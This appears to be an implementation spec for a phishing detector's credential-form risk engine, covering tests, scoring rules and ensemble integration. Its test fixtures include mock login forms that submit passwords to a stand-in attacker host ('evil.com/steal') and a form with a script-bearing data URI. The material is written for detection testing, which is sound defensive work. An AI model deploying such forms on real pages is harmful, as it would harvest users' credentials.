
# Usage
self.logger.info(f"Assessing form: {form_id} on {self._sanitize_url_for_logging(page_url)}")

# Graceful degradation
try:
    url_analysis = analyze_form_destination(form, page_url, form_id)
except Exception as e:
    self.logger.warning(f"URL analysis failed for {form_id}: {e}")
    # Create placeholder with error status
    url_analysis = {
        'analysis_status': 'failed',
        'errors': [str(e)]
    }
```

---

## 8. Testing Strategy

### 8.1 Unit Tests (Target: 50+ tests)

**Test File**: `phishguard/backend/tests/test_credential_risk_engine.py`

#### Test Categories

1. **Risk Factor Detection** (18 tests)
   - test_detect_data_uri_credential_form (critical factor)
   - test_detect_javascript_uri_credential_form (critical factor)
   - test_detect_public_ip_destination (critical factor)
   - test_detect_private_ip_destination (medium factor)
   - test_detect_cross_origin_password_with_brand_mismatch (high factor)
   - test_detect_cross_origin_password_non_whitelisted (high factor)
   - test_detect_hidden_credential_form (medium factor)
   - test_detect_submit_button_cross_origin_override (medium factor)
   - test_detect_suspicious_field_names (low factor)
   - test_detect_external_redirect_parameter (low factor)
   - test_oauth_google_recognized (OAuth detection)
   - test_oauth_microsoft_recognized (OAuth detection)
   - test_oauth_github_recognized (OAuth detection)
   - test_oauth_parameters_medium_confidence (OAuth detection)
   - test_oauth_keywords_low_confidence (OAuth detection)
   - test_no_oauth_flow_detected (OAuth detection)
   - test_factor_combinations (multiple factors)
   - test_correlated_factors_not_double_counted (anti-pattern)

2. **Risk Scoring** (12 tests)
   - test_critical_flag_overrides_all (data URI → 0.92)
   - test_oauth_high_confidence_reduces_risk (Google login → 0.15)
   - test_oauth_medium_confidence_moderate_risk (unknown OAuth → 0.35)
   - test_cross_origin_with_brand_mismatch (→ 0.82)
   - test_cross_origin_without_brand_mismatch (→ 0.68)
   - test_multiple_medium_factors_compound (→ 0.55)
   - test_single_medium_factor (→ 0.45)
   - test_low_factors_minimal_risk (→ 0.25)
   - test_no_factors_minimal_risk (→ 0.05)
   - test_score_range_validation (all scores 0.0-1.0)
   - test_risk_level_mapping (score → level)
   - test_grouped_scoring_vs_additive (verify not sum)

3. **Confidence Calculation** (8 tests)
   - test_confidence_url_analysis_failed (→ 0.4 penalty)
   - test_confidence_url_analysis_partial (→ 0.7 penalty)
   - test_confidence_no_password_detected (→ 0.6 penalty)
   - test_confidence_password_no_username (→ 0.8 penalty)
   - test_confidence_critical_finding_boost (→ 1.2x)
   - test_confidence_factor_specific (uses factor confidence)
   - test_confidence_minimum_floor (≥ 0.1)
   - test_confidence_not_affected_by_factor_count (anti-pattern)

4. **Data Completeness** (4 tests)
   - test_completeness_all_succeeded (→ 1.0)
   - test_completeness_url_analysis_failed (→ 0.66)
   - test_completeness_url_analysis_partial (→ 0.83)
   - test_completeness_independent_of_confidence

5. **Evidence Aggregation** (10 tests)
   - test_assess_page_single_credential_form
   - test_assess_page_multiple_credential_forms
   - test_assess_page_no_credential_forms (return 0.0 risk, not error)
   - test_assess_page_mixed_forms (credential + non-credential)
   - test_assess_page_highest_risk_form_identification
   - test_assess_page_malformed_html_graceful
   - test_assess_page_empty_html_error
   - test_assess_page_invalid_url_error
   - test_form_identifier_generation (id > name > form_index)
   - test_page_level_aggregation

6. **Ensemble Evidence Generation** (5 tests)
   - test_generate_ensemble_evidence_available
   - test_generate_ensemble_evidence_unavailable (no forms)
   - test_generate_ensemble_evidence_error (analysis failed)
   - test_generate_ensemble_evidence_format_compliance
   - test_generate_ensemble_evidence_risk_factors_structure

7. **Error Handling** (5 tests)
   - test_invalid_page_url_raises_valueerror
   - test_empty_html_content_raises_valueerror
   - test_url_analysis_failure_partial_assessment
   - test_field_analysis_failure_graceful
   - test_malformed_form_data_graceful

8. **Security Tests** (5 tests)
   - test_no_network_calls_socket_patch
   - test_no_network_calls_dns_patch
   - test_url_sanitization_in_logs
   - test_no_field_values_in_output
   - test_no_pii_in_evidence_summary

**Total Unit Tests**: 67 tests (exceeds 50 target)

### 8.2 Integration Tests (NEW - Target: 5 tests)

**Test File**: `phishguard/backend/tests/test_credential_integration.py`

1. **End-to-End Pipeline**
   ```python
   def test_end_to_end_credential_analysis():
       """Test full pipeline: HTML → extract_forms → analyze_form_fields → analyze_form_destination → assess_page."""
       html = '''<html><body>
           <form id="login" action="https://evil.com/steal" method="POST">
               <input type="text" name="username">
               <input type="password" name="password">
               <button type="submit">Login</button>
           </form>
       </body></html>'''
       
       engine = CredentialRiskEngine()
       assessment = engine.assess_page("https://example.com/login", html)
       
       assert assessment['overall_risk_score'] > 0.6  # Cross-origin password
       assert assessment['credential_forms'] == 1
       assert assessment['analysis_status'] == 'completed'
       assert len(assessment['form_assessments']) == 1
       
       form_assessment = assessment['form_assessments'][0]
       assert form_assessment['form_identifier'] == 'login'
       assert form_assessment['risk_level'] in ('high', 'critical')
       assert any('cross-origin' in str(r).lower() for r in form_assessment['primary_risks'])
   ```

2. **Multiple Forms Handling**
   ```python
   def test_multiple_forms_separate_assessment():
       """Test page with login + search + comment forms (only login is credential form)."""
       html = '''<html><body>
           <form id="search" action="/search"><input type="text" name="q"></form>
           <form id="login" action="https://evil.com/steal">
               <input type="text" name="user">
               <input type="password" name="pass">
           </form>
           <form id="comment" action="/comment"><textarea name="text"></textarea></form>
       </body></html>'''
       
       engine = CredentialRiskEngine()
       assessment = engine.assess_page("https://example.com", html)
       
       assert assessment['total_forms'] == 3
       assert assessment['credential_forms'] == 1  # Only login form
       assert assessment['highest_risk_form'] == 'login'
       assert len(assessment['form_assessments']) == 1  # Only credential form assessed
   ```

3. **OAuth Flow Recognition**
   ```python
   def test_oauth_flow_low_risk():
       """Test legitimate Google OAuth login is not flagged as high risk."""
       html = '''<html><body>
           <form action="https://accounts.google.com/o/oauth2/auth?client_id=123&redirect_uri=...">
               <input type="email" name="identifier">
               <input type="password" name="password">
           </form>
       </body></html>'''
       
       engine = CredentialRiskEngine()
       assessment = engine.assess_page("https://example-app.com/login", html)
       
       assert assessment['overall_risk_score'] < 0.3  # OAuth flow mitigates
       assert assessment['overall_confidence'] > 0.7
       
       form_assessment = assessment['form_assessments'][0]
       assert form_assessment['risk_level'] in ('minimal', 'low')
       # Check evidence mentions OAuth
       assert 'oauth' in form_assessment['evidence_summary'].lower() or \
              'google' in form_assessment['evidence_summary'].lower()
   ```

4. **Error Recovery**
   ```python
   def test_url_analysis_failure_partial_assessment():
       """Test graceful handling when URL analysis fails (e.g., network error)."""
       # Mock analyze_form_destination to raise exception
       with patch('credential_module.url_analyzer.analyze_form_destination') as mock:
           mock.side_effect = Exception("Network error")
           
           html = '''<form><input type="password" name="pass"></form>'''
           engine = CredentialRiskEngine()
           assessment = engine.assess_page("https://example.com", html)
           
           # Should not crash, returns partial assessment with low confidence
           assert assessment['analysis_status'] == 'partial'
           assert assessment['overall_confidence'] < 0.5
           assert assessment['data_completeness'] < 1.0
   ```

5. **Ensemble Integration**
   ```python
   def test_ensemble_evidence_format_integration():
       """Test generated evidence matches ensemble module expectations."""
       html = '''<form action="https://evil.com/steal">
           <input type="password" name="pass">
       </form>'''
       
       engine = CredentialRiskEngine()
       assessment = engine.assess_page("https://example.com", html)
       evidence = engine.generate_ensemble_evidence(assessment)
       
       # Verify structure matches ensemble expectations
       assert 'engine_status' in evidence
       assert evidence['engine_status']['status'] == 'available'
       assert isinstance(evidence['engine_status']['applicable'], bool)
       
       assert 'risk_factors' in evidence
       assert len(evidence['risk_factors']) > 0
       for factor in evidence['risk_factors']:
           assert 'title' in factor
           assert 'description' in factor
           assert 'severity' in factor
           assert factor['source'] == 'credential_guardian'
       
       assert 'credential_features' in evidence
       assert isinstance(evidence['credential_features'], list)
       
       assert 'score_percent' in evidence
       assert 0 <= evidence['score_percent'] <= 100
       
       assert 'confidence_percent' in evidence
       assert 0 <= evidence['confidence_percent'] <= 100
   ```

### 8.3 Test Data Requirements

```python
# Fixture: Critical risk - data URI
CRITICAL_DATA_URI = {
    "html": '''<form action="data:text/html,<script>alert(1)</script>">
        <input type="password" name="pass">
    </form>''',
    "expected_risk_score": lambda s: s >= 0.9,
    "expected_risk_level": "critical"
}

# Fixture: High risk - cross-origin with brand mismatch
HIGH_RISK_BRAND_MISMATCH = {
    "html": '''<form action="https://evil.com/steal">
        <input type="text" name="username">
        <input type="password" name="password">
    </form>''',
    "page_url": "https://secure-paypal-login.com",
    "expected_risk_score": lambda s: 0.7 <= s <= 0.9,
    "expected_risk_level": lambda l: l in ("high", "critical")
}

# Fixture: Low risk - OAuth Google
LOW_RISK_OAUTH = {
    "html": '''<form action="https://accounts.google.com/signin/v2/identifier">
        <input type="email" name="email">
        <input type="password" name="password">
    </form>''',
    "expected_risk_score": lambda s: s < 0.3,
    "expected_risk_level": lambda l: l in ("minimal", "low")
}

# Fixture: No credential forms
NO_CREDENTIALS = {
    "html": '''<form action="/search">
        <input type="text" name="q">
        <button>Search</button>
    </form>''',
    "expected_risk_score": 0.0,
    "expected_credential_forms": 0
}
```

---

## 9. Integration Architecture (CORRECTED)

### 9.1 Ensemble Module Integration

**Actual Endpoint**: `/api/analyze-ensemble/` (from `phishguard/backend/main.py`)

**Integration Point**: `calculate_ensemble_score()` in `fusion_engine.py`

```python
# In phishguard/backend/ensemble_module/fusion_engine.py

async def calculate_ensemble_score(
    url: str,
    text: str = None,
    image_bytes: bytes = None,
    vision_status: dict | None = None
) -> dict:
    """Fuses outputs from URL ML, NLP, Vision, Domain Intelligence, and Credential Guardian."""
    
    # ... existing code for ML, NLP, Vision, Domain ...
    
    # NEW: Credential Guardian Integration
    credential_result = None
    credential_evidence = None
    
    # Get HTML content from domain intelligence (if available)
    html_content = None
    if domain_result and 'html_content' in domain_result:
        html_content = domain_result['html_content']
    # OR from screenshot capture
    elif vision_result and 'html_content' in vision_result:
        html_content = vision_result['html_content']
    
    if html_content:
        try:
            from credential_module.risk_engine import CredentialRiskEngine
            
            engine = CredentialRiskEngine()
            
            # Assess credential forms
            page_assessment = engine.assess_page(url, html_content)
            
            # Generate ensemble-compatible evidence
            credential_evidence = engine.generate_ensemble_evidence(page_assessment)
            
            # Add to engine status
            engine_status['credential_guardian'] = credential_evidence['engine_status']
            
            # Add risk factors to XAI
            if credential_evidence['risk_factors']:
                for risk_factor in credential_evidence['risk_factors']:
                    reasons.append(risk_factor['description'])
            
            # Store for XAI payload
            credential_result = page_assessment
            
        except Exception as e:
            logging.error(f"Credential Guardian error: {e}")
            engine_status['credential_guardian'] = {
                'status': 'error',
                'reason': str(e),
                'applicable': True
            }
    else:
        # No HTML available
        engine_status['credential_guardian'] = {
            'status': 'unavailable',
            'reason': 'No HTML content available for credential analysis',
            'applicable': False
        }
    
    # ... existing meta-learner fusion ...
    
    # Build XAI payload
    xai_payload = _build_xai_structured(
        url=url,
        risk_level=risk_level,
        scores=scores,
        ml_result=ml_result,
        nlp_result=nlp_result,
        vision_result=vision_result,
        domain_result=domain_result,
        threat_result=threat_result,
        redirect_analysis=redirect_analysis,
        credential_result=credential_result,  # NEW
        engine_status=engine_status
    )
    
    # Add credential features to XAI
    if credential_evidence and credential_evidence['credential_features']:
        xai_payload['credential_features'] = credential_evidence['credential_features']
    
    # ... existing response assembly ...
    
    return {
        "ensemble_score_percent": round(final_score * 100, 2),
        "confidence": round(final_score * 100, 2),
        "ensemble_risk_level": risk_level,
        "analysis_status": analysis_status,
        "engine_status": engine_status,  # ← Now includes credential_guardian
        "fusion_method": fusion_method,
        "xai_summary": xai_summary,
        "xai": xai_payload,  # ← Now includes credential_features
        "reasons": reasons,  # ← Now includes credential reasons
        "individual_scores_percent": returned_scores,
        "redirect_analysis": redirect_analysis
    }
```

### 9.2 HTML Source

**DO NOT fetch HTML independently**. Receive HTML from:

**Option A: Domain Intelligence** (preferred):
```python
# In domain_service.py or domain_intelligence.py
def analyze_domain(url: str) -> dict:
    # ... existing domain analysis ...
    
    # If HTML was fetched during redirect unwrapping:
    result['html_content'] = html_content  # Add this
    
    return result
```

**Option B: Screenshot Pipeline**:
```python
# In vision_module/screenshot_pipeline.py
def capture_screenshot(url: str) -> dict:
    # ... existing screenshot capture ...
    
    # If page HTML is available:
    result['html_content'] = page_source  # Add this
    
    return result
```

**Security Boundary**: Credential Guardian never fetches URLs directly. All fetching goes through:
- `domain_module.redirect_unwrapper.validate_url_for_fetch(url)` - SSRF protection
- `domain_module.redirect_unwrapper.unwrap_url(url)` - Safe fetching

### 9.3 Reusable Components

```python
# SSRF validation (reuse existing)
from domain_module.redirect_unwrapper import validate_url_for_fetch

# Logging (reuse existing)
import logging
logger = logging.getLogger("phishguard.credential_guardian")

# URL utilities (reuse existing)
from urllib.parse import urlparse, urljoin

# DO NOT create new:
# - HTML fetching functions
# - SSRF validation logic
# - URL normalization (use existing in url_analyzer)
```

---

## 10. Deliverables Checklist

### 10.1 Code Artifacts

- [ ] `phishguard/backend/credential_module/risk_engine.py` (700-900 lines)
  - CredentialRiskEngine class
  - assess_page() method
  - generate_ensemble_evidence() method
  - Private helper methods
  - OAuth detection logic
  - Grouped risk scoring
  - Comprehensive docstrings

- [ ] `phishguard/backend/credential_module/__init__.py` (update)
  - Bump version to 1.3.0
  - Export CredentialRiskEngine
  - Update module docstring

- [ ] `phishguard/backend/tests/test_credential_risk_engine.py` (1200+ lines, 67 tests)
  - 18 risk factor detection tests
  - 12 risk scoring tests
  - 8 confidence calculation tests
  - 4 data completeness tests
  - 10 evidence aggregation tests
  - 5 ensemble evidence tests
  - 5 error handling tests
  - 5 security tests

- [ ] `phishguard/backend/tests/test_credential_integration.py` (NEW file, 400+ lines, 5 tests)
  - End-to-end pipeline test
  - Multiple forms test
  - OAuth flow recognition test
  - Error recovery test
  - Ensemble integration test

### 10.2 Documentation

- [ ] Update `phishguard/backend/credential_module/README.md`
  - Add Task 4 section
  - Document risk factors
  - Document OAuth detection
  - Document ensemble integration
  - Add usage examples

- [ ] Add docstrings to all public methods
  - Google style format
  - Type hints required
  - Examples included

- [ ] Add inline comments for complex logic
  - Risk scoring rules
  - OAuth detection patterns
  - Confidence calculation

### 10.3 Testing

- [ ] All 67 unit tests pass
- [ ] All 5 integration tests pass
- [ ] Total: 235+ tests (168 existing + 67 new + 5 integration)
- [ ] Code coverage ≥ 90% for risk_engine.py
- [ ] Network isolation verified (socket.socket patched, assert_not_called)
- [ ] Performance: <100ms per form assessment

### 10.4 Integration

- [ ] Ensemble integration tested manually
- [ ] HTML source from domain intelligence verified
- [ ] engine_status format matches expectations
- [ ] xai.risk_factors format matches expectations
- [ ] No breaking changes to existing ensemble code

### 10.5 Git Workflow

- [ ] Verify clean working tree before starting
- [ ] Create feature branch from phase2-module1-credential-guardian
- [ ] Stage only Task 4 files:
  - risk_engine.py
  - __init__.py (modified)
  - test_credential_risk_engine.py
  - test_credential_integration.py
  - README.md (modified)
- [ ] Commit message: `feat(credential-guardian): implement contextual credential risk engine (Task 4)`
- [ ] Verify unrelated files untouched
- [ ] Run full test suite before commit
- [ ] Push to remote branch

---

## 11. Success Criteria

### 11.1 Functional Success

✅ **PASS** if:
1. Risk engine correctly uses `extract_forms`, `analyze_form_fields`, `analyze_form_destination`
2. OAuth flows (Google, Microsoft, GitHub) receive low risk scores (<0.3)
3. Cross-origin password submissions receive high risk scores (>0.6) unless OAuth
4. Data URI credential forms receive critical risk scores (>0.9)
5. Public IPs receive higher risk than private IPs
6. No credential forms return 0.0 risk (not error)
7. Failed URL analysis returns low confidence (not assumed safe)
8. Confidence reflects evidence reliability (not # of factors)
9. Data completeness tracks technical success rate
10. Page-level assessment correctly aggregates form-level risks
11. Ensemble evidence format matches actual structure
12. All 72 tests pass (67 unit + 5 integration)
13. Code coverage ≥ 90%

❌ **FAIL** if:
- OAuth flows flagged as high risk
- Cross-origin alone triggers critical risk (without context)
- Non-phishing factors (autocomplete, labels) increase risk
- Naive additive scoring used (sum of weights)
- Missing evidence interpreted as safe
- Failed analysis crashes or returns error status
- Ensemble integration breaks existing structure
- Any security test fails

### 11.2 Security Success

✅ **PASS** if:
1. Zero network calls (verified with patch/assert_not_called)
2. All inputs validated (reject None/empty/malformed)
3. No PII in logs or evidence summaries
4. No credential values accessed or stored
5. URLs sanitized before logging
6. Graceful error handling (no stack traces in output)
7. All 5 security tests pass

### 11.3 Integration Success

✅ **PASS** if:
1. Ensemble module can import and call CredentialRiskEngine
2. HTML source comes from domain intelligence (not independent fetch)
3. engine_status['credential_guardian'] added successfully
4. xai.risk_factors accepts credential-specific risks
5. xai.credential_features added without breaking structure
6. Backward compatible (pages without HTML return unavailable status)
7. No changes required to existing ensemble scoring
8. All 5 integration tests pass

---

## 12. Risk Mitigation

### 12.1 Technical Risks

| Risk | Likelihood | Impact | Mitigation |
|------|------------|--------|------------|
| **OAuth false positives** | Low | High | Implemented provider recognition + confidence levels |
| **Ensemble integration breaks** | Low | High | Integration tests verify structure compatibility |
| **Performance degradation** | Low | Medium | Performance targets documented; measure during testing |
| **Correlated factors double-count** | Medium | Medium | Grouped risk model explicitly avoids this |

### 12.2 Process Risks

| Risk | Likelihood | Impact | Mitigation |
|------|------------|--------|------------|
| **Scope creep (meta-learner retraining)** | Medium | Medium | Strictly defer to Module 2; V2 contract is explicit |
| **Incomplete OAuth detection** | Medium | Medium | Start with high-confidence providers only; expand in Module 2 |
| **Function name mismatches** | Low | High | V2 contract verified against actual code |

---

## 13. Minimum Viable Implementation (MVP)

For one developer with limited time, implement in this order:

### Phase 1: Core Engine (4 hours)

1. Create `risk_engine.py` file structure (30 min)
2. Implement `assess_page()` orchestration (1 hour)
3. Implement critical risk factors only (1.5 hours):
   - data_uri_credential_form
   - public_ip_destination_with_credentials
   - cross_origin_password_with_brand_mismatch
4. Simple grouped scoring (1 hour):
   ```python
   if critical_factor: return 0.92
   elif high_factor: return 0.75
   else: return 0.2
   ```

### Phase 2: OAuth Detection (2 hours)

5. Implement provider recognition (Google, Microsoft only) (1 hour)
6. Add OAuth mitigation to scoring (1 hour)

### Phase 3: Basic Tests (3 hours)

7. Write 20 critical tests (3 hours):
   - 5 risk factor tests (data URI, IP, cross-origin, OAuth)
   - 5 risk scoring tests
   - 5 evidence aggregation tests
   - 3 ensemble integration tests
   - 2 security tests

### Phase 4: Ensemble Integration (2 hours)

8. Implement `generate_ensemble_evidence()` (1 hour)
9. Manual integration test with fusion_engine (1 hour)

**Total MVP**: 11 hours (within 10-14 hour estimate)

**Defer to Later**:
- Medium/low risk factors (add in polish phase)
- Full 72 test suite (MVP has 20 critical tests)
- Private IP distinction (treat as public IP in MVP)
- Advanced OAuth patterns (start with exact domains)
- Complete documentation (add after MVP validated)

---

## 14. Acceptance Criteria (MEASURABLE)

### 14.1 Correctness Criteria

- [ ] Same-origin credential forms: risk_score < 0.3 (not high-risk by default)
- [ ] Cross-origin to Google OAuth: risk_score < 0.3 (recognized provider)
- [ ] Cross-origin to unknown domain: risk_score ≥ 0.6 (high risk)
- [ ] Data URI credential form: risk_score ≥ 0.9 (critical)
- [ ] Public IP destination: risk_score ≥ 0.85 (critical)
- [ ] No credential forms: risk_score = 0.0, credential_forms = 0 (not error)
- [ ] Failed URL analysis: confidence < 0.5 (not assumed safe)

### 14.2 Performance Targets (Not Benchmarked)

**Target Performance** (estimated based on Tasks 1-3 test execution times):
- Single form assessment: <50ms target (not benchmarked)
- 10 forms on page: <500ms total target (not benchmarked)
- HTML parsing overhead: <200ms for 100KB HTML (based on existing parser tests)

**Measurement Approach** (future benchmark implementation):

```python
import timeit
from credential_module.risk_engine import CredentialRiskEngine

engine = CredentialRiskEngine()

# Benchmark: Single form assessment
def assess_single_form():
    engine.assess_page("https://example.com/login", html_single_form)

elapsed = timeit.timeit(assess_single_form, number=100) / 100
print(f"Average time per single form: {elapsed*1000:.2f}ms")

# Benchmark: Multiple forms
def assess_multiple_forms():
    engine.assess_page("https://example.com/forms", html_ten_forms)

elapsed = timeit.timeit(assess_multiple_forms, number=50) / 50
print(f"Average time for 10 forms: {elapsed*1000:.2f}ms")
```

**Status:** These are targets, not measured benchmarks. Actual performance will be measured during Task 4 implementation and optimized if needed.

### 14.3 Test Coverage Criteria

- [ ] Code coverage: ≥90% for risk_engine.py (measured with pytest-cov)
- [ ] Branch coverage: ≥85% for risk scoring logic
- [ ] All 67 unit tests pass
- [ ] All 5 integration tests pass
- [ ] Zero test failures on existing 168 tests (no regression)

### 14.4 Security Criteria

- [ ] Network calls: 0 (verified with mock patches)
- [ ] PII leakage: 0 (manual code review + test verification)
- [ ] Input validation: 100% of public methods validate inputs
- [ ] Error exposure: 0 stack traces in public output

**Note**: False positive rate cannot be measured without labeled validation dataset. Document known limitations instead.

---

## 15. Post-Task 4 Roadmap

### 15.1 Immediate Validation (Week 1)

1. **Manual Testing**
   - Test against known phishing sites (PhishTank dataset)
   - Test against legitimate OAuth flows (Google/Microsoft/GitHub)
   - Verify no false positives on internal corporate sites

2. **Performance Profiling**
   - Measure actual execution time on production pages
   - Identify bottlenecks if >100ms per form
   - Optimize if needed

### 15.2 Phase II Module 2 (Meta-Learner Integration)

3. **Extract Features for Training**
   - Convert credential_features to numeric feature vector
   - Collect labeled dataset (phishing vs legitimate forms)
   - Retrain meta-learner with credential features

4. **Expand OAuth Recognition**
   - Add more providers (Apple, Facebook, LinkedIn)
   - Add OAuth parameter validation
   - Reduce false positives further

### 15.3 Phase II Module 3 (JavaScript Analysis)

5. **Dynamic Form Detection**
   - Detect JavaScript-modified form actions
   - Monitor form submission events
   - Integrate with browser instrumentation

---

## 16. Version Control

### 16.1 Changes from V1

| Section | Change | Reason |
|---------|--------|--------|
| **Input Contract** | Use `extract_forms`, `analyze_form_fields`, `analyze_form_destination` | Verified actual function names |
| **Output Contract** | Use `engine_status`, `xai.risk_factors`, `xai.credential_features` | Verified actual ensemble structure |
| **Integration** | Target `/api/analyze-ensemble/` | Verified actual endpoint |
| **Risk Model** | Grouped contextual rules | Avoid double-counting, add OAuth detection |
| **Risk Factors** | Removed autocomplete, labels, minimal fields | Not phishing indicators |
| **Risk Factors** | Added OAuth/SSO detection | Critical for false positive reduction |
| **Confidence** | Evidence reliability, not factor count | Correct statistical interpretation |
| **Testing** | Added data completeness tests | Track technical success separately |
| **Estimate** | 10-14 hours (was 8-12) | Account for ensemble integration complexity |

### 16.2 Verified Assumptions

✅ **VERIFIED**:
- Function names: `extract_forms`, `analyze_form_fields`, `analyze_form_destination`
- Ensemble endpoint: `/api/analyze-ensemble/`
- Ensemble response structure: `engine_status`, `xai`, `individual_scores_percent`
- XAI evidence format: `risk_factors`, `engine_signals`, features arrays
- HTML source: Available from domain intelligence
- SSRF protection: `validate_url_for_fetch()` exists
- Network isolation tests: Use `with patch()` context managers

### 16.3 Remaining Assumptions

⚠️ **UNVERIFIED** (but low risk):
- Domain intelligence actually returns `html_content` in response (may need to add)
- Ensemble module can import from credential_module (should work, same backend/)
- Performance target <100ms achievable (will measure in testing)

---

## 17. Final Approval

**Contract Status**: ✅ **APPROVED FOR TASK 4 IMPLEMENTATION**

**Prerequisites Verified** (V2):
- ✅ Tasks 1-3 committed (7c74f57, f6e94da, 7612221)
- ✅ 168 unit tests passing (verified)
- ✅ 26 security tests passing (verified, including network isolation)
- ✅ Function names verified against actual code
- ✅ Ensemble integration architecture verified
- ✅ XAI evidence format verified
- ✅ OAuth detection designed
- ✅ Grouped risk model defined

**Implementation Authorization**: ✅ **PROCEED WITH TASK 4** using this V2 contract.

**Estimated Completion**: 10-14 hours (solo developer, includes testing and integration)

**Review Checkpoints**:
1. After implementing core engine + OAuth detection (6 hours)
2. After implementing tests (10 hours)
3. Before final commit (pre-commit review with full test suite)

**Success Probability**: High (V2 contract based on verified architecture)

---

## Appendix A: Example Assessment Output

```json
{
  "page_url": "https://fake-bank-login.com/signin",
  "overall_risk_score": 0.82,
  "overall_confidence": 0.85,
  "data_completeness": 1.0,
  "total_forms": 1,
  "credential_forms": 1,
  "highest_risk_form": "loginForm",
  "analysis_status": "completed",
  "assessed_at": "2026-11-21T10:30:00Z",
  "engine_version": "1.3.0",
  "form_assessments": [
    {
      "form_identifier": "loginForm",
      "risk_score": 0.82,
      "confidence": 0.85,
      "data_completeness": 1.0,
      "risk_level": "critical",
      "analysis_status": "completed",
      "primary_risks": [
        {
          "factor_id": "cross_origin_password_with_brand_mismatch",
          "severity": "high",
          "description": "Password form submits to different domain with brand impersonation (fake-bank-login.com → evil-collector.com, brand: bank)",
          "evidence": {
            "page_domain": "fake-bank-login.com",
            "action_domain": "evil-collector.com",
            "detected_brand": "bank",
            "is_cross_origin": true
          },
          "confidence": 0.9
        }
      ],
      "evidence_summary": "This login form is highly suspicious. It contains password credentials but submits to a different domain (evil-collector.com) while the page appears to impersonate a bank. The cross-origin submission combined with brand impersonation strongly indicates a phishing attempt.",
      "field_evidence": {
        "total_fields": 2,
        "has_credentials": true,
        "credential_fields": {"username": 1, "password": 1},
        "highest_sensitivity": "high"
      },
      "url_evidence": {
        "action_analysis": {
          "resolved_url": "https://evil-collector.com/steal.php",
          "is_ip_address": false
        },
        "origin_comparison": {
          "same_origin": false,
          "page_hostname": "fake-bank-login.com",
          "action_hostname": "evil-collector.com"
        },
        "brand_mismatch": {
          "has_mismatch": true,
          "mismatch_type": "brand_keyword_mismatch",
          "confidence": 0.8
        }
      },
      "structural_evidence": {
        "method": "POST",
        "total_inputs": 2,
        "has_submit_button": true
      },
      "assessed_at": "2026-11-21T10:30:00Z",
      "engine_version": "1.3.0"
    }
  ]
}
```

---

## Appendix B: Risk Factor Quick Reference

| Factor ID | Severity | Condition | Risk Score Contribution |
|-----------|----------|-----------|-------------------------|
| `data_uri_credential_form` | Critical | Credentials + data: URI | → 0.92 |
| `javascript_uri_credential_form` | Critical | Credentials + javascript: URI | → 0.92 |
| `public_ip_destination_with_credentials` | Critical | Credentials + public IP | → 0.92 |
| `cross_origin_password_with_brand_mismatch` | High | Cross-origin + password + brand mismatch | → 0.82 |
| `cross_origin_password_non_whitelisted` | High | Cross-origin + password + not OAuth | → 0.68 |
| `private_ip_destination` | Medium | Private IP (10.x, 192.168.x) | → 0.45 |
| `hidden_credential_form` | Medium | Form/fields hidden | → 0.45 |
| `submit_button_cross_origin_override` | Medium | Button formaction cross-origin | → 0.45 |
| `suspicious_field_names` | Low | Obfuscated names | → 0.25 |
| `external_redirect_parameter` | Low | redirect_url param | → 0.25 |

**OAuth Mitigation**:
- Recognized provider (Google/Microsoft/GitHub): → 0.15 (overrides cross-origin)
- OAuth parameters (medium confidence): → 0.35
- OAuth keywords only (low confidence): No automatic override

---

**End of Contract V2**

*This document serves as the corrected implementation specification for Task 4 based on verified source code architecture. No additional requirements documents are needed. Implementation must strictly follow this V2 contract.*
